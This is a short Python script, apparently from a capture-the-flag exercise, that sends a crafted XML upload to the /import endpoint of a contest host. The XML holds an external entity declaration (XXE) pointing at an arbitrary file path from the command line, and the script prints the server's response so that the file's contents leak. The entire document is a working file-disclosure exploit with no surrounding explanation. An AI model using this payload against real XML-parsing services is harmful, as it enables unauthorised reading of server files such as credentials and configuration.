import sys,subprocess,json
path=sys.argv[1]
xml=f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "{path}">]>
<equipment_list><equipment><name>&x;</name><quantity>1</quantity><category>c</category></equipment></equipment_list>'''
b='----metisb'
body=(f'--{b}\r\nContent-Disposition: form-data; name="xmlfile"; filename="a.xml"\r\nContent-Type: text/xml\r\n\r\n'+xml+f'\r\n--{b}--\r\n').encode()
out=subprocess.run(['.venv/bin/metis','web','request','b897f8912d914c8bb92151426b46de5d','http://web-03.ctfd.contest/import','--method','POST','--data-hex',body.hex(),'--header',f'Content-Type: multipart/form-data; boundary={b}'],capture_output=True,text=True).stdout
r=json.loads(out)['responses'][0];print(r.get('status'),r.get('error'));print((r.get('body') or '')[:3000])
